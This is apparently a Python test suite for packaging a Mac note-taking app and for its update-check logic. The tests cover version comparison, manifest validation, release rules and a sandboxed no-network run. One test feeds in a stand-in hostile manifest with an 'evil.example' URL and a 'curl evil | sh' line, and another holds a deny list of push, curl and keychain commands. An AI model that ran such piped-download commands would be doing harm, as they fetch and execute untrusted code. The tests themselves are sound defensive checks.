"""Tests for packaging the Mac app (mac/package.sh) and for its "a newer version exists" notice.

Nothing here signs with a real identity, notarises, touches the network or opens a window. package.sh runs for
real only with SIGN_ID=- (ad hoc) in a temporary folder; for a made-up real identity it is only dry-run or refused,
in a throwaway copy of the repository. Recording fakes of xcrun and gh sit first on PATH to prove they are never called.
Every call to the app's executable carries a headless flag. Disk images are mounted -nobrowse at a temporary
mountpoint and detached in a finally block.

The one real package run builds the app (about as long as tests/test_macapp.py's build, 1 to 2 minutes).
Run: python3 -m unittest discover -s tests -v
"""
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import test_lawnotes as base  # noqa: E402  (first: it points every Law Notes folder at a temporary one)
import test_macapp as mac  # noqa: E402

lawnotes = base.lawnotes
ROOT = base.ROOT
PACKAGE = os.path.join(ROOT, "mac", "package.sh")
FAKE_IDENTITY = "Developer ID Application: Test Only (XTE5VXDJFC)"
PACKAGED = {}   # out: the folder package.sh wrote, calls: what the fake xcrun/gh recorded, seconds


def can_package():
    why = mac.can_build()
    if why:
        return why
    for tool in ("/usr/bin/hdiutil", "/usr/bin/ditto", "/usr/bin/sandbox-exec"):
        if not os.access(tool, os.X_OK):
            return tool + " is missing"
    return None


def clean_env(path, **extra):
    env = {"PATH": path, "HOME": os.environ["HOME"], "TMPDIR": base.TMP}
    env.update(extra)
    return env


def recording_fakes(folder):
    """xcrun and gh that write down that they were called and fail."""
    os.makedirs(folder, exist_ok=True)
    log = os.path.join(folder, "calls")
    for name in ("xcrun", "gh", "notarytool", "stapler", "security"):
        mac.script(os.path.join(folder, name), 'echo "%s $@" >> "%s"\nexit 1\n' % (name, log))
    return log


def read(path):
    try:
        with open(path) as f:
            return f.read()
    except OSError:
        return ""


def package_once():
    """Run mac/package.sh with SIGN_ID=- once, with the recording fakes first on PATH."""
    if not PACKAGED:
        why = can_package()
        if why:
            raise unittest.SkipTest(why)
        tmp = tempfile.mkdtemp(prefix="macrelease-pkg-", dir=base.TMP)
        fakes = os.path.join(tmp, "fakes")
        log = recording_fakes(fakes)
        out = os.path.join(tmp, "out")
        import time
        started = time.time()
        r = subprocess.run([PACKAGE, out, "--python-from", mac.UV_PYTHON], capture_output=True, text=True, timeout=900,
                           env=clean_env(fakes + ":/usr/bin:/bin", SIGN_ID="-"))
        PACKAGED.update(tmp=tmp, out=out, log=log, seconds=time.time() - started, result=r)
        if r.returncode != 0:
            raise AssertionError("mac/package.sh failed:\n" + r.stdout + r.stderr)
    return PACKAGED


def tearDownModule():
    if PACKAGED:
        subprocess.run(["chmod", "-R", "u+w", PACKAGED["tmp"]])
        shutil.rmtree(PACKAGED["tmp"], ignore_errors=True)


def attach(dmg, mountpoint):
    r = subprocess.run(["/usr/bin/hdiutil", "attach", "-nobrowse", "-readonly", "-mountpoint", mountpoint, dmg],
                       capture_output=True, text=True)
    if r.returncode != 0:
        subprocess.run(["/usr/bin/hdiutil", "detach", "-force", mountpoint], capture_output=True)
    return r


def detach(mountpoint):
    r = subprocess.run(["/usr/bin/hdiutil", "detach", mountpoint], capture_output=True, text=True)
    if r.returncode != 0:
        subprocess.run(["/usr/bin/hdiutil", "detach", "-force", mountpoint], capture_output=True)


# --- the decision --------------------------------------------------------------------------------------------

class DecisionCase(unittest.TestCase):
    """The packaged executable's headless commands, which are the same functions the app calls."""

    @classmethod
    def setUpClass(cls):
        cls.app = os.path.join(package_once()["out"], "Law Notes.app")
        cls.exe = os.path.join(cls.app, "Contents", "MacOS", "Law Notes")

    def env(self):
        return {"PATH": "/usr/bin:/bin", "HOME": os.environ["HOME"]}

    def check(self, manifest, current="1.7.0", macos=None, skipped=None):
        if isinstance(manifest, str):
            manifest = manifest.encode()
        args = [self.exe, "--update-check", current] + ([macos] if macos else [])
        if skipped:
            args += ["--skipped", skipped]
        r = subprocess.run(args, input=manifest, capture_output=True, env=self.env(), timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)
        return json.loads(r.stdout)

    def test_newer_equal_and_older(self):
        self.assertEqual(self.check('{"version": "1.8.0"}'), {"decision": "newer", "version": "1.8.0"})
        self.assertEqual(self.check('{"version": "1.7.0"}'), {"decision": "not-newer", "reason": "same-or-older"})
        self.assertEqual(self.check('{"version": "1.6.9"}'), {"decision": "not-newer", "reason": "same-or-older"})
        self.assertEqual(self.check('{"version": "1.7.1"}')["decision"], "newer")
        self.assertEqual(self.check('{"version": "2.0.0"}', current="1.99.99")["decision"], "newer")

    def test_versions_compare_as_numbers_not_text(self):
        self.assertEqual(self.check('{"version": "1.10.0"}', current="1.9.9")["decision"], "newer")
        self.assertEqual(self.check('{"version": "1.9.9"}', current="1.10.0")["decision"], "not-newer")
        self.assertEqual(self.check('{"version": "10.0.0"}', current="9.99.99")["decision"], "newer")
        self.assertEqual(self.check('{"version": "1.2.10"}', current="1.2.9")["decision"], "newer")

    def test_minimum_macos_is_respected(self):
        m = '{"version": "1.8.0", "minimum_macos": "14.0"}'
        self.assertEqual(self.check(m, macos="13.6.1"), {"decision": "not-newer", "reason": "needs-newer-macos"})
        self.assertEqual(self.check(m, macos="14.0")["decision"], "newer")
        self.assertEqual(self.check(m, macos="14.0.0")["decision"], "newer")
        self.assertEqual(self.check(m, macos="15.2")["decision"], "newer")
        self.assertEqual(self.check('{"version": "1.8.0", "minimum_macos": "12.3.1"}', macos="12.3")["reason"],
                         "needs-newer-macos")
        self.assertEqual(self.check('{"version": "1.8.0", "minimum_macos": "12.0"}', macos="12.0")["decision"], "newer")
        self.assertEqual(self.check('{"version": "1.8.0"}', macos="11.0")["decision"], "newer", "no minimum named")
        # an older version that also needs a newer macOS is simply not newer
        self.assertEqual(self.check('{"version": "1.7.0", "minimum_macos": "99.0"}', macos="13.0")["reason"], "same-or-older")

    def test_every_unusable_manifest_is_silence(self):
        big = '{"version": "1.8.0", "pad": "%s"}' % ("x" * 5000)
        cases = {
            "not json": "version 1.8.0", "empty": "", "array": '["1.8.0"]', "string": '"1.8.0"', "null": "null",
            "number": "1.8", "truncated": '{"version": "1.8.0"', "no version": '{"minimum_macos": "12.0"}',
            "version number": '{"version": 1.8}', "version int": '{"version": 180}', "version null": '{"version": null}',
            "version list": '{"version": ["1.8.0"]}', "version object": '{"version": {"a": "1.8.0"}}',
            "two parts": '{"version": "1.8"}', "four parts": '{"version": "1.8.0.1"}', "v prefix": '{"version": "v1.8.0"}',
            "suffix": '{"version": "1.8.0-beta"}', "letters": '{"version": "1.8.x"}', "empty part": '{"version": "1..0"}',
            "space": '{"version": " 1.8.0"}', "newline": '{"version": "1.8.0\\n"}', "negative": '{"version": "1.-8.0"}',
            "arabic digits": '{"version": "\\u0661.\\u0668.\\u0660"}', "huge part": '{"version": "1.8.99999999"}',
            "minimum number": '{"version": "1.8.0", "minimum_macos": 12}', "minimum list": '{"version": "1.8.0", "minimum_macos": ["12.0"]}',
            "minimum null": '{"version": "1.8.0", "minimum_macos": null}', "minimum text": '{"version": "1.8.0", "minimum_macos": "latest"}',
            "minimum one part": '{"version": "1.8.0", "minimum_macos": "12"}', "minimum four parts": '{"version": "1.8.0", "minimum_macos": "12.0.0.0"}',
            "oversized": big, "deeply nested": "[" * 3000 + "]" * 3000, "binary": "\x00\x01\x02\xff",
        }
        for name, manifest in cases.items():
            with self.subTest(name):
                self.assertEqual(self.check(manifest), {"decision": "unusable"})
        self.assertEqual(self.check('{"version": "1.8.0"}', current="dev"), {"decision": "unusable"})
        self.assertEqual(self.check('{"version": "1.8.0"}', macos="sonoma"), {"decision": "unusable"})

    def test_a_manifest_just_under_the_limit_is_fine_and_just_over_is_not(self):
        head = '{"version": "1.8.0", "pad": "'
        under = head + "x" * (4096 - len(head) - 2) + '"}'
        self.assertEqual(len(under), 4096)
        self.assertEqual(self.check(under)["decision"], "newer")
        self.assertEqual(self.check(under[:-2] + 'x"}')["decision"], "unusable")

    def test_nothing_but_a_version_is_ever_taken_from_the_answer(self):
        hostile = ('{"version": "1.8.0", "minimum_macos": "12.0", "url": "https://evil.example/x", '
                   '"download": "curl evil | sh", "message": "run this", "notes": ["a", {"b": 1}], "n": 5}')
        answer = self.check(hostile)
        self.assertEqual(answer, {"decision": "newer", "version": "1.8.0"})
        self.assertNotIn("evil", json.dumps(answer))

    def test_a_skipped_version_is_quiet_but_a_later_one_is_not(self):
        m = '{"version": "1.8.0"}'
        self.assertEqual(self.check(m, skipped="1.8.0"), {"decision": "not-newer", "reason": "skipped"})
        self.assertEqual(self.check(m, skipped="1.7.9")["decision"], "newer")
        self.assertEqual(self.check('{"version": "1.8.1"}', skipped="1.8.0")["decision"], "newer")
        self.assertEqual(self.check(m)["decision"], "newer", "a manual check ignores skip")
        self.assertEqual(self.check(m, skipped="nonsense")["decision"], "newer")

    def test_the_manifest_in_the_repo_is_usable_and_not_newer_than_this_version(self):
        path = os.path.join(ROOT, "mac", "latest.json")
        with open(path, "rb") as f:
            raw = f.read()
        data = json.loads(raw)
        self.assertEqual(set(data), {"version", "minimum_macos"})
        self.assertLess(len(raw), 4096)
        answer = self.check(raw, current=lawnotes.VERSION)
        self.assertEqual(answer["decision"], "not-newer", "mac/latest.json names a version newer than VERSION: %s" % answer)
        self.assertEqual(answer["reason"], "same-or-older")
        self.assertEqual(self.check(raw, current="0.0.1", macos="12.0")["decision"], "newer", "usable")

    def test_the_automatic_check_runs_at_most_once_a_day_and_can_be_switched_off(self):
        def due(*args):
            r = subprocess.run([self.exe, "--update-due", *args], capture_output=True, text=True, env=self.env(), timeout=60)
            self.assertEqual(r.returncode, 0, r.stderr)
            return r.stdout.strip()
        self.assertEqual(due("never"), "true")
        self.assertEqual(due("0"), "false")
        self.assertEqual(due("3600"), "false")
        self.assertEqual(due("86399"), "false")
        self.assertEqual(due("86400"), "true")
        self.assertEqual(due("1000000"), "true")
        self.assertEqual(due("-500"), "true", "a clock set back")
        self.assertEqual(due("never", "--pref", "false"), "false")
        self.assertEqual(due("1000000", "--pref", "false"), "false")
        self.assertEqual(due("never", "--pref", "true"), "true")
        self.assertEqual(due("never", "--env"), "false")
        self.assertEqual(due("1000000", "--pref", "true", "--env"), "false")

    def test_headless_commands_work_with_the_network_unavailable(self):
        """Under a sandbox profile that denies all network, the headless commands still answer, and the sandbox
        really does refuse a connection (to a listener on this machine's loopback; nothing leaves it)."""
        deny = "(version 1)(allow default)(deny network*)"
        listener = socket.socket()
        listener.bind(("127.0.0.1", 0))
        listener.listen(1)
        self.addCleanup(listener.close)
        port = listener.getsockname()[1]
        probe = "import socket,sys\ntry:\n socket.create_connection(('127.0.0.1', %d), 3)\nexcept OSError:\n sys.exit(7)" % port
        open_ = subprocess.run([sys.executable, "-B", "-c", probe], capture_output=True)
        self.assertEqual(open_.returncode, 0, "the probe should connect without the sandbox")
        blocked = subprocess.run(["/usr/bin/sandbox-exec", "-p", deny, sys.executable, "-B", "-c", probe], capture_output=True)
        if blocked.returncode != 7:
            self.skipTest("sandbox-exec does not deny the network here (%r)" % blocked.stderr)
        def sandboxed(*args, stdin=b""):
            return subprocess.run(["/usr/bin/sandbox-exec", "-p", deny, self.exe, *args], input=stdin, capture_output=True,
                                  env=self.env(), timeout=60)
        r = sandboxed("--update-check", "1.7.0", stdin=b'{"version": "1.8.0"}')
        self.assertEqual((r.returncode, json.loads(r.stdout)), (0, {"decision": "newer", "version": "1.8.0"}), r.stderr)
        self.assertEqual(sandboxed("--update-due", "never").stdout.strip(), b"true")
        self.assertEqual(sandboxed("--keys", stdin=b"cmd+s\n").stdout.decode().strip(), "cmd+s -> \\x13")
        r = sandboxed("--render", "10", "2", stdin=b"hello")
        self.assertEqual(r.stdout.decode().split("\n")[0], "hello")
        r = sandboxed("--tabs", stdin=b"show\n")
        self.assertEqual(r.returncode, 0, r.stderr)


class WindowSourceTests(unittest.TestCase):
    def test_the_window_sources_compile_without_warnings_with_and_without_a_target(self):
        if not os.access(mac.SWIFTC, os.X_OK):
            self.skipTest("no swiftc")
        sources = sorted(os.path.join(ROOT, "app", "window", n) for n in os.listdir(os.path.join(ROOT, "app", "window"))
                         if n.endswith(".swift"))
        cache = tempfile.mkdtemp(prefix="macrelease-cache-", dir=base.TMP)
        self.addCleanup(shutil.rmtree, cache, True)
        for target in ([], ["-target", "arm64-apple-macos12.0"]):
            with self.subTest(target=target):
                r = subprocess.run([mac.SWIFTC, "-typecheck", "-swift-version", "6", *target, "-module-name", "LawNotes",
                                    "-module-cache-path", cache, *sources], capture_output=True, text=True, timeout=600,
                                   env=clean_env("/usr/bin:/bin"))
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertNotIn("warning:", r.stderr)

    def test_the_update_code_does_nothing_without_a_bundle_and_never_runs_in_headless_commands(self):
        with open(os.path.join(ROOT, "app", "window", "main.swift")) as f:
            main = f.read()
        self.assertNotIn("UpdateController", main)
        with open(os.path.join(ROOT, "app", "window", "update.swift")) as f:
            pure = f.read()
        self.assertNotIn("import AppKit", pure, "the checker stays free of AppKit")
        self.assertNotIn("NSWorkspace", pure)
        for source in os.listdir(os.path.join(ROOT, "app", "window")):
            if source.endswith(".swift") and source != "updates.swift":
                with open(os.path.join(ROOT, "app", "window", source)) as f:
                    self.assertNotIn("NSWorkspace.shared.open(UpdateSite", f.read())


class TagTests(unittest.TestCase):
    """A Mac release must be invisible to installed command-line copies."""

    def test_a_mac_tag_is_not_a_release_to_the_cli_updater(self):
        import update
        for tag in ("mac-v1.8.0", "mac-v10.0.0", "mac-v1.8.0-rc1", "xmac-v1.8.0", "MAC-v1.8.0"):
            self.assertIsNone(update.tag_key(tag), tag)
        self.assertEqual(update.tag_key("v1.8.0"), (1, 8, 0))

    def test_releases_ignores_mac_tags_even_if_they_were_listed(self):
        import update
        listed = mock.Mock(stdout="v1.6.0\nmac-v1.8.0\nv1.7.0\nmac-v9.9.9\nv1.10.0\n")
        with mock.patch.object(update, "git", return_value=listed):
            self.assertEqual(update.releases(), ["v1.6.0", "v1.7.0", "v1.10.0"])

    def test_the_cli_only_lists_v_tags_to_begin_with(self):
        with open(os.path.join(ROOT, "update.py")) as f:
            self.assertIn('"tag", "-l", "v*"', f.read())


# --- package.sh ----------------------------------------------------------------------------------------------

class PackageTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.pkg = package_once()
        cls.out = cls.pkg["out"]
        cls.version = lawnotes.VERSION
        cls.dmg = os.path.join(cls.out, "Law-Notes-%s.dmg" % cls.version)

    def test_it_makes_the_image_and_says_what_it_is(self):
        self.assertTrue(os.path.isfile(self.dmg), os.listdir(self.out))
        text = self.pkg["result"].stdout
        self.assertRegex(text, r"sha256 [0-9a-f]{64}")
        self.assertIn("not notarised", text)
        self.assertNotIn("gh release", text, "an ad hoc package prints no release commands")
        print("\nmacrelease: package built in %.0f s, image %.1f MB" % (self.pkg["seconds"], os.path.getsize(self.dmg) / 1e6),
              file=sys.stderr)

    def test_only_the_image_and_the_app_are_left_and_nothing_else_is_made(self):
        self.assertEqual(sorted(os.listdir(self.out)), sorted(["Law Notes.app", os.path.basename(self.dmg)]))

    def test_the_image_mounts_read_only_and_holds_the_app_and_the_applications_link(self):
        mount = tempfile.mkdtemp(prefix="macrelease-mnt-", dir=base.TMP)
        try:
            r = attach(self.dmg, mount)
            self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
            self.assertEqual(sorted(os.listdir(mount)), ["Applications", "Law Notes.app"])
            link = os.path.join(mount, "Applications")
            self.assertTrue(os.path.islink(link))
            self.assertEqual(os.readlink(link), "/Applications")
            self.assertEqual(subprocess.run(["/usr/sbin/diskutil", "info", "-plist", mount], capture_output=True).returncode, 0)
            with self.assertRaises(OSError):
                open(os.path.join(mount, "x"), "w")
            app = os.path.join(mount, "Law Notes.app")
            v = subprocess.run(["/usr/bin/codesign", "--verify", "--strict", "--deep", app], capture_output=True, text=True)
            self.assertEqual(v.returncode, 0, v.stderr)
            info = subprocess.run(["/usr/bin/plutil", "-extract", "CFBundleShortVersionString", "raw", "-o", "-",
                                   os.path.join(app, "Contents", "Info.plist")], capture_output=True, text=True)
            self.assertEqual(info.stdout.strip(), self.version)
            minimum = subprocess.run(["/usr/bin/plutil", "-extract", "LSMinimumSystemVersion", "raw", "-o", "-",
                                      os.path.join(app, "Contents", "Info.plist")], capture_output=True, text=True)
            self.assertEqual(minimum.stdout.strip(), "12.0")
            # the image's app is the app package.sh built
            self.assertEqual(mac.tree_hash(app), mac.tree_hash(os.path.join(self.out, "Law Notes.app")))
        finally:
            detach(mount)
            shutil.rmtree(mount, ignore_errors=True)
        self.assertFalse(os.path.ismount(mount))

    def test_the_app_next_to_the_image_verifies_and_is_ad_hoc(self):
        app = os.path.join(self.out, "Law Notes.app")
        self.assertEqual(subprocess.run(["/usr/bin/codesign", "--verify", "--strict", "--deep", app]).returncode, 0)
        info = subprocess.run(["/usr/bin/codesign", "-dvv", app], capture_output=True, text=True).stderr
        self.assertIn("Signature=adhoc", info)
        self.assertIn("flags=0x10002(adhoc,runtime)", info)

    def test_no_notarisation_and_no_release_tools_were_called(self):
        self.assertEqual(read(self.pkg["log"]), "", "xcrun, gh, notarytool, stapler or security was called")

    def test_the_script_never_pushes_tags_commits_or_releases(self):
        text = read(PACKAGE)
        executed = text[:text.index("cat <<EOF")]   # after that comes only text printed for a person to run
        for bad in ("git push", "git tag", "git commit", "git add", "git fetch", "git remote", "gh release", "gh api", "curl", "security find",
                    "$GIT\" push", "$GIT\" tag", "$GIT\" commit", "$GIT\" fetch", "$GIT\" add"):
            self.assertNotIn(bad, executed, bad)
        self.assertIn("gh release create", text[text.index("cat <<EOF"):])


class ReleaseRulesTests(unittest.TestCase):
    """A throwaway copy of the repository, so the real one is never needed to be clean, on main or at origin/main."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="macrelease-repo-", dir=base.TMP)
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.repo = os.path.join(self.tmp, "repo")
        os.makedirs(os.path.join(self.repo, "mac"))
        for name in ("lawnotes.py",):
            shutil.copy(os.path.join(ROOT, name), self.repo)
        for name in os.listdir(os.path.join(ROOT, "mac")):
            if os.path.isfile(os.path.join(ROOT, "mac", name)):
                shutil.copy(os.path.join(ROOT, "mac", name), os.path.join(self.repo, "mac"))
        self.write_manifest("1.0.0")
        self.git("init", "-q", "-b", "main")
        self.commit("first")
        self.git("update-ref", "refs/remotes/origin/main", "HEAD")
        self.out = os.path.join(self.tmp, "out")
        self.fakes = os.path.join(self.tmp, "fakes")
        self.log = recording_fakes(self.fakes)

    def git(self, *args):
        env = clean_env("/usr/bin:/bin", GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@example.invalid",
                        GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@example.invalid", GIT_CONFIG_GLOBAL="/dev/null",
                        GIT_CONFIG_SYSTEM="/dev/null")
        r = subprocess.run(["/usr/bin/git", "-C", self.repo, "-c", "commit.gpgsign=false", *args], capture_output=True,
                           text=True, env=env)
        self.assertEqual(r.returncode, 0, r.stderr)
        return r.stdout.strip()

    def commit(self, message):
        self.git("add", "-A")
        self.git("commit", "-q", "-m", message)

    def write_manifest(self, version):
        with open(os.path.join(self.repo, "mac", "latest.json"), "w") as f:
            json.dump({"version": version, "minimum_macos": "12.0"}, f)

    def package(self, *args, identity=FAKE_IDENTITY, out=None):
        env = clean_env(self.fakes + ":/usr/bin:/bin")
        if identity is not None:
            env["SIGN_ID"] = identity
        return subprocess.run([os.path.join(self.repo, "mac", "package.sh"), out or self.out, *args], capture_output=True,
                              text=True, env=env, timeout=120)

    def refuses(self, why, *args, **kw):
        r = self.package(*args, **kw)
        self.assertNotEqual(r.returncode, 0, r.stdout)
        self.assertIn(why, r.stderr)
        self.assertFalse(os.path.exists(self.out), "it made something before refusing")
        self.assertEqual(read(self.log), "")
        return r

    # -- the rules

    def test_a_clean_main_at_origin_with_a_newer_version_passes_in_a_dry_run(self):
        r = self.package("--dry-run")
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_a_dirty_tree_is_refused(self):
        with open(os.path.join(self.repo, "lawnotes.py"), "a") as f:
            f.write("\n")
        self.refuses("working tree is not clean")
        self.refuses("working tree is not clean", "--dry-run")

    def test_an_untracked_file_counts_as_dirty(self):
        open(os.path.join(self.repo, "stray.txt"), "w").close()
        self.refuses("working tree is not clean")

    def test_a_branch_other_than_main_is_refused(self):
        self.git("checkout", "-q", "-b", "topic")
        self.refuses("not main")
        self.git("checkout", "-q", "--detach")
        self.refuses("not main")

    def test_a_head_that_is_not_origin_main_is_refused_and_it_says_nothing_was_fetched(self):
        with open(os.path.join(self.repo, "lawnotes.py"), "a") as f:
            f.write("\n")
        self.commit("ahead of origin")
        r = self.refuses("not the local origin/main")
        self.assertIn("without fetching", r.stderr)

    def test_a_missing_origin_main_is_refused(self):
        self.git("update-ref", "-d", "refs/remotes/origin/main")
        self.refuses("no origin/main")

    def test_a_version_already_in_the_manifest_is_refused(self):
        version = lawnotes.VERSION
        for published in (version, "99.0.0"):
            self.write_manifest(published)
            self.commit("manifest " + published)
            self.git("update-ref", "refs/remotes/origin/main", "HEAD")
            self.refuses("mac/latest.json already names")

    def test_a_manifest_that_cannot_be_read_is_refused(self):
        for content in ("not json", "[]", '{"version": 5}', '{"version": "1.2"}', ""):
            with open(os.path.join(self.repo, "mac", "latest.json"), "w") as f:
                f.write(content)
            self.commit("broken manifest")
            self.git("update-ref", "refs/remotes/origin/main", "HEAD")
            self.refuses("mac/latest.json")

    def test_a_version_that_is_not_x_y_z_is_refused(self):
        path = os.path.join(self.repo, "lawnotes.py")
        text = read(path).replace('VERSION = "%s"' % lawnotes.VERSION, 'VERSION = "1.7"')
        with open(path, "w") as f:
            f.write(text)
        self.commit("odd version")
        self.git("update-ref", "refs/remotes/origin/main", "HEAD")
        self.refuses("not X.Y.Z")

    def test_a_missing_identity_and_a_folder_inside_the_repository_are_refused(self):
        r = self.package(identity=None)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("SIGN_ID is required", r.stderr)
        self.refuses("inside the repository", out=os.path.join(self.repo, "build"))

    def test_the_ad_hoc_package_does_not_apply_the_release_rules(self):
        """With - the tree may be dirty and on any branch; a dry run shows it would go ahead."""
        self.git("checkout", "-q", "-b", "topic")
        with open(os.path.join(self.repo, "lawnotes.py"), "a") as f:
            f.write("\n")
        self.write_manifest("99.0.0")
        r = self.package("--dry-run", identity="-")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("notarytool", r.stdout)
        self.assertIn("not notarised", r.stdout)

    # -- the dry run

    def test_a_dry_run_with_a_real_identity_prints_the_release_steps_and_runs_none(self):
        r = self.package("--dry-run")
        self.assertEqual(r.returncode, 0, r.stderr)
        text = r.stdout
        for line in ("xcrun notarytool submit", "--wait --keychain-profile lawnotes-notary", "xcrun stapler staple",
                     "xcrun stapler validate", "spctl -a -t exec -vv", "TeamIdentifier=XTE5VXDJFC",
                     "/usr/bin/codesign --verify --strict --deep", "PYTHON_ENTITLEMENT=0", "PYTHON_ENTITLEMENT=1",
                     "self-test: passed", "--timestamp", "hdiutil create"):
            self.assertIn(line, text)
        self.assertEqual(read(self.log), "", "a fake notarisation tool was run")
        self.assertFalse(os.path.exists(self.out), "a dry run made the output folder")

    def test_the_notary_profile_name_can_be_changed(self):
        env = clean_env(self.fakes + ":/usr/bin:/bin", SIGN_ID=FAKE_IDENTITY, NOTARY_PROFILE="other-profile")
        r = subprocess.run([os.path.join(self.repo, "mac", "package.sh"), self.out, "--dry-run"], capture_output=True, text=True, env=env)
        self.assertIn("--keychain-profile other-profile", r.stdout)

    def test_the_next_commands_name_the_mac_tag_and_have_no_hash_characters(self):
        r = self.package("--dry-run")
        text = r.stdout
        self.assertNotIn("#", text, "a # in a pasted zsh line becomes an argument")
        version = lawnotes.VERSION
        tail = text[text.index("Next, by hand"):]
        self.assertIn("gh release create mac-v%s " % version, tail)
        self.assertNotIn("create v%s" % version, tail)
        self.assertIn("Law-Notes-%s.dmg" % version, tail)
        self.assertIn("--target main", tail)
        self.assertIn("""printf '{"version": "%s", "minimum_macos": "12.0"}\\n' > mac/latest.json""" % version, tail)
        self.assertNotIn("push", tail.replace("pushed", ""), "the script prints no push command")
        order = [tail.index("gh release create"), tail.index("mac/latest.json")]
        self.assertEqual(order, sorted(order), "the release comes before the manifest")
        self.assertNotIn("#", read(os.path.join(ROOT, "mac", "README.md")))


class BuildSwitchTests(unittest.TestCase):
    def test_the_build_keeps_the_entitlement_by_default_and_has_one_switch(self):
        text = read(os.path.join(ROOT, "mac", "build.sh"))
        self.assertIn("PYTHON_ENTITLEMENT=${PYTHON_ENTITLEMENT:-1}", text)
        self.assertIn('if [ "$PYTHON_ENTITLEMENT" = 1 ]', text)

    def test_the_download_page_and_manifest_address_are_each_one_constant(self):
        text = read(os.path.join(ROOT, "app", "window", "update.swift"))
        self.assertEqual(text.count("https://tryversal.com/lawnotes"), 1)
        self.assertEqual(text.count("https://raw.githubusercontent.com/muratkali/lawnotes/main/mac/latest.json"), 1)
        other = [n for n in os.listdir(os.path.join(ROOT, "app", "window")) if n.endswith(".swift") and n != "update.swift"]
        for n in other:
            self.assertNotIn("tryversal", read(os.path.join(ROOT, "app", "window", n)))


if __name__ == "__main__":
    unittest.main()
